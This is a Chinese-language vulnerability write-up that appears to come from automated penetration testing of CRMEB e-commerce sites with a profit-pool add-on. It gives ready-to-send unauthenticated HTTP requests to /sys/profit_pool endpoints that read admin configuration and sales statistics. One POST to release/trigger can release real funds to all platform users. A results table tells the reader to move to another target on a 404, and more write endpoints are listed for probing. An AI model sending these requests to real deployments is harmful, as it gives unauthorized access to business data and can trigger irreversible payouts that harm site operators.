# CRMEB /sys/profit_pool 整组路由缺失鉴权 —— 零凭据读配置 + 无鉴权触发资金释放

> 本条由两轮实测合并：task#71（finding#82，读面四接口）＋ task#139（finding#88，写面 release/trigger）。

## 1. 适用面
- CRMEB（PHP）系站点，后台管理路由前缀 `/sys`（adminapi）。
- 重点是有「权益池 / 资金池 / 分销返佣」二开模块的部署：字段 `release_rate`、`rebate_rate`、`round_targets`、`pool_target`、`daily_issue_rate`、`consume_value_ratio`、`cv_convert_*` 属该模块自有字段，不是 CRMEB 原生商城字段。
- 前端入口通常为 `/equity_pool/admin/equity_pool_overview.html`（该页 JS 自己就会打这批接口）。

## 2. 前置条件
- 无需账号、无需 Cookie / Token / Authorization。
- 与 `/sys` 其它管理接口同 vhost（即不是独立的前置网关白名单）。
- 建议 `--noproxy '*'`，本地代理会改变源 IP/回包，容易把「被 WAF 拦」误判成「接口不存在」。

## 3. 读面：请求与回显（原文）

### 3.1 权益池核心配置
```
GET /sys/profit_pool/config HTTP/2
Host: <target>
User-Agent: <UA>
Accept: application/json
```
```
HTTP/2 200   (521 字节)
{"status":200,"message":"success","data":{"id":1,"pool_target":1,"pool_base":0,"release_rate":25,"visible_threshold":100,"rebate_rate":30,"pool_current":0,"pool_status":0,"distribute_amount":0,"last_release_time":null,"daily_issue_enabled":0,"daily_issue_rate":5,"round_targets":"[1,2,4,8,16,32,64,128,256,512,1024,2048,4096,8192,16384,32768,65536,131072,262144,524288,1048576,2097152,4194304,8388608,16777216,33554432,67108864]","consume_value_ratio":5,"cv_convert_enabled":0,"cv_convert_ratio":5,"legacy_cv_release":0}}
```

### 3.2 资金池概览（config + 经营统计）
```
GET /sys/profit_pool/overview HTTP/2
Host: <target>
User-Agent: <UA>
```
```
HTTP/2 200
{"status":200,"message":"success","data":{
  "config":{"release_rate":25,"rebate_rate":30,"daily_issue_rate":5,"visible_threshold":100,
            "pool_current":0,"pool_target":1,
            "round_targets":"[1,2,4,8,16,32,64,128,256,512,1024,2048,4096,8192,16384,32768,65536,131072,262144,524288,1048576,2097152,4194304,8388608,16777216,33554432,67108864]"},
  "stats":{"user_count":27,"total_consume":192582.22,"total_promotion_points":174318.97}}}
```
> `stats` 是管理员侧经营总览，属后台专属数据；未登录可读即已构成越权。

### 3.3 释放记录 / 权益返佣列表（空列表也返回 success 数据包）
```
GET /sys/profit_pool/release/lst?page=1&limit=100 HTTP/2
GET /sys/profit_pool/equity_rebate_list?page=1&limit=15&keyword=&include_internal_test=0 HTTP/2
```
```
HTTP/2 200   (63 字节 / 71 字节)
```

## 4. 写面：无鉴权资金释放触发（本条的增量）

### 4.1 请求
```
POST /sys/profit_pool/release/trigger HTTP/2
Host: <target>
Content-Type: application/json

{}
```
（无 Cookie、无 X-Token）

### 4.2 回显
```
HTTP/2 200
{"status":400,"message":"资金池尚未跨过新的里程节点（当前 0）","data":{"pool_current":0}}
```

### 4.3 判读
- 返回的是**业务状态错误**（池未跨轮次目标），不是 `{"status":400,"message":"请登录"}`，也不是 401/302 —— 说明请求已经进到控制器并执行业务判断，鉴权中间件根本没挂。
- 拦截条件只有池状态：`pool_current(0) < pool_target/下一档 round_targets(1)`。一旦池内有 ≥1 的进账，该接口即可被**任何未认证者**触发，按 `release_rate=25` 向全平台用户释放资金 → 真实资金分发能力，不只是信息泄露。
- 这也是把本条从「读配置」升级为 high 的原因。

## 5. 负控：排除「全站放行」
无 token 请求同站标准 /sys 接口，全部返回需登录：
```
GET /sys/user/detail/1              → {"status":400,"message":"请登录"}
GET /sys/member_spec/profile/lst    → {"status":400,"message":"请登录"}
GET /sys/seckill/platform/lst       → {"status":400,"message":"请登录"}
GET /sys/double11/lst               → {"status":400,"message":"请登录"}
GET /sys/system/merchant/lst        → {"status":400,"message":"请登录"}
```
⇒ `/sys` 前缀整体是有会话中间件的，唯独 `profit_pool` 整组（含写接口）漏挂。

## 6. 判据速记
| 现象 | 结论 |
|---|---|
| 200 + `{"status":200,"message":"success","data":{...}}` 且含 pool_/release_rate/rebate_rate/round_targets | 读面非预期成立 |
| POST release/trigger 返回「资金池尚未跨过新的里程节点」等业务错误 | 写面无鉴权，漏洞成立 |
| POST release/trigger 返回「请登录」/401/302 | 该部署写面有鉴权（或网关不同） |
| 200 + `{"status":400,"message":"请登录"}` | 鉴权生效（对照项），不是漏洞 |
| 404 | 该部署没有 profit_pool 模块，换目标 |
| 200 但 data 字段全 0 / 列表空 | 接口通但业务未配置；仍属非预期，情报价值有限 |
| 403 / 302 跳登录页 | 有前置网关或改版，需重新核对该路由前缀 |

## 7. 影响与后续
- 零凭据拿到资金池/权益池全部发放参数 + 后台经营统计，可据此推算轮次、释放节奏与资金规模。
- 写面 `release/trigger` 的鉴权缺口 = 潜在的全平台资金释放开关；实际危害取决于池内余额是否跨过轮次目标。
- 同类可继续排查（均需先确认无鉴权、且只能用无副作用姿势）：`/sys/profit_pool/release/issue`、`/sys/profit_pool/config` 的更新（PUT/POST）、`daily_toggle` 等。

## 8. 操作纪律
- 读接口随便打；写接口**只做一次单发证明**，且必须先读 `pool_current` 与 `round_targets`，确认 `pool_current < 下一档目标` 才允许打 `release/trigger`。
- 绝不在池内已有余额时重复调用；该操作不可逆，且会真实向全平台用户发钱。
- 全程不要改 config、不要调用任何发放/提现类写接口做「顺手验证」。

## 9. 附：抓包路径
真浏览器打开 `/equity_pool/admin/equity_pool_overview.html` 后，页面自身 JS 会发起上述读取请求，抓包即可获得未改写的完整 query 与字段名（task#71：browser/net_admin_*/0005-0008；task#139：p3_20261110_061435__sys_profit_pool_overview.body 等）。